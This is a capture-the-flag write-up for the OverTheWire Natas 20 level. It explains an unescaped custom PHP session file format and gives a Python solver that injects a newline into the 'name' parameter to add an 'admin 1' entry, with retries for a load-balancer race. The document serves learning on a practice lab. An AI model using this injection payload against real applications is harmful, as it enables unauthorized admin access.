# Natas 20 → Level 21

## Level Task
Log in as an admin user to get the Natas 21 password. The UI only exposes a way to change the username.

## My Understanding
The source code implements a custom session handler that writes `$_SESSION` data to a file as plain `key value\n` lines, with no escaping. Since the `name` parameter is written directly into the session file, injecting a literal newline into the `name` value lets us smuggle in an extra line — effectively adding our own `admin 1` entry to our own session data. Because the backend runs behind a load balancer with per-server local session storage, a write might land on a different backend than a later read, causing intermittent failures that need retrying.

## Solution
```python
#!/usr/bin/env python3
"""
natas20 solver.

The level's custom session handler writes $_SESSION out as plain
"key value\n" lines with no escaping. Since $_SESSION["name"] is set
directly from the "name" request parameter, putting a literal newline
in that parameter lets us inject an extra "admin 1" line into our own
session file.

Because natas runs behind multiple backend servers that each have
their own local session-file storage, a write on one request can land
on a different backend than a later read -> intermittent
"Session file doesn't exist" in the debug log. This script retries
until it either sees success directly, or sees it on a follow-up read.
"""

import sys
import time
import requests

HOST = "http://natas20.natas.labs.overthewire.org/"
USERNAME = "natas20"
PASSWORD = "[CURRENT-LEVEL_PASSWORD]"
PAYLOAD_NAME = "foo\nadmin 1"    # literal newline -> injected "admin 1" line

MAX_ATTEMPTS = 30
SLEEP_BETWEEN = 0.3


def is_admin(body: str) -> bool:
    return "You are an admin" in body


def attempt(session: requests.Session, auth) -> tuple[bool, str]:
    # Single request: set the malicious name AND check the result in one go.
    r = session.get(
        HOST,
        params={"name": PAYLOAD_NAME, "debug": 1},
        auth=auth,
        timeout=10,
    )
    return is_admin(r.text), r.text


def follow_up_read(session: requests.Session, auth) -> tuple[bool, str]:
    # Plain read, no "name" param, so we don't clobber the injected line.
    r = session.get(HOST, params={"debug": 1}, auth=auth, timeout=10)
    return is_admin(r.text), r.text


def main():
    if PASSWORD == "CHANGE_ME":
        print("Edit the script and set PASSWORD first.")
        sys.exit(1)

    auth = (USERNAME, PASSWORD)
    session = requests.Session()  # persists the PHPSESSID cookie across requests

    for i in range(1, MAX_ATTEMPTS + 1):
        print(f"[{i}] sending injection request...")
        ok, body = attempt(session, auth)
        if ok:
            print("Admin confirmed on the injection request itself!")
            print_credentials_block(body)
            return

        ok, body = follow_up_read(session, auth)
        if ok:
            print("Admin confirmed on follow-up read!")
            print_credentials_block(body)
            return

        if "Session file doesn't exist" in body:
            print("    backend mismatch (session file not found there), retrying...")
        else:
            print("    not admin yet, retrying...")

        time.sleep(SLEEP_BETWEEN)

    print("Gave up after", MAX_ATTEMPTS, "attempts. Try increasing MAX_ATTEMPTS "
          "or re-check the payload/credentials.")


def print_credentials_block(body: str):
    # crude extraction of the <pre>...</pre> block for readability
    start = body.find("<pre>")
    end = body.find("</pre>")
    if start != -1 and end != -1:
        print(body[start + 5:end])
    else:
        print(body)


if __name__ == "__main__":
    main()
```

## Command Breakdown
- `HOST`, `USERNAME`, `PASSWORD` — target URL and current-level credentials.
- `PAYLOAD_NAME = "foo\nadmin 1"` — the malicious value containing a literal newline to inject a second session line.
- `MAX_ATTEMPTS`, `SLEEP_BETWEEN` — retry budget and delay to work around the load-balancer/session-file race condition.
- `def is_admin(body):` — helper that checks whether the response text indicates admin access.
- `def attempt(session, auth):` — sends the malicious `name` parameter and immediately checks the response for admin confirmation.
- `def follow_up_read(session, auth):` — sends a plain, non-destructive read request (no `name` param) in case the admin status only shows up on a subsequent request.
- `def main():` — orchestrates the retry loop: on each iteration, try the injection request, then a follow-up read, checking both for success and printing status along the way.
- `time.sleep(SLEEP_BETWEEN)` — small pause between retries to give the backend session storage time to settle.
- `def print_credentials_block(body):` — extracts and prints just the `<pre>` block of the response for cleaner output.
- `if __name__ == "__main__": main()` — standard Python entry point.

## Key Takeaways
- Custom session serialization formats without proper escaping are vulnerable to injection via special characters (like newlines).
- Distributed backends with independent local state (e.g., session files per server behind a load balancer) can introduce race conditions that attackers (and defenders) need to account for.
- Retrying with small delays is a practical way to work around non-deterministic backend routing issues during exploitation.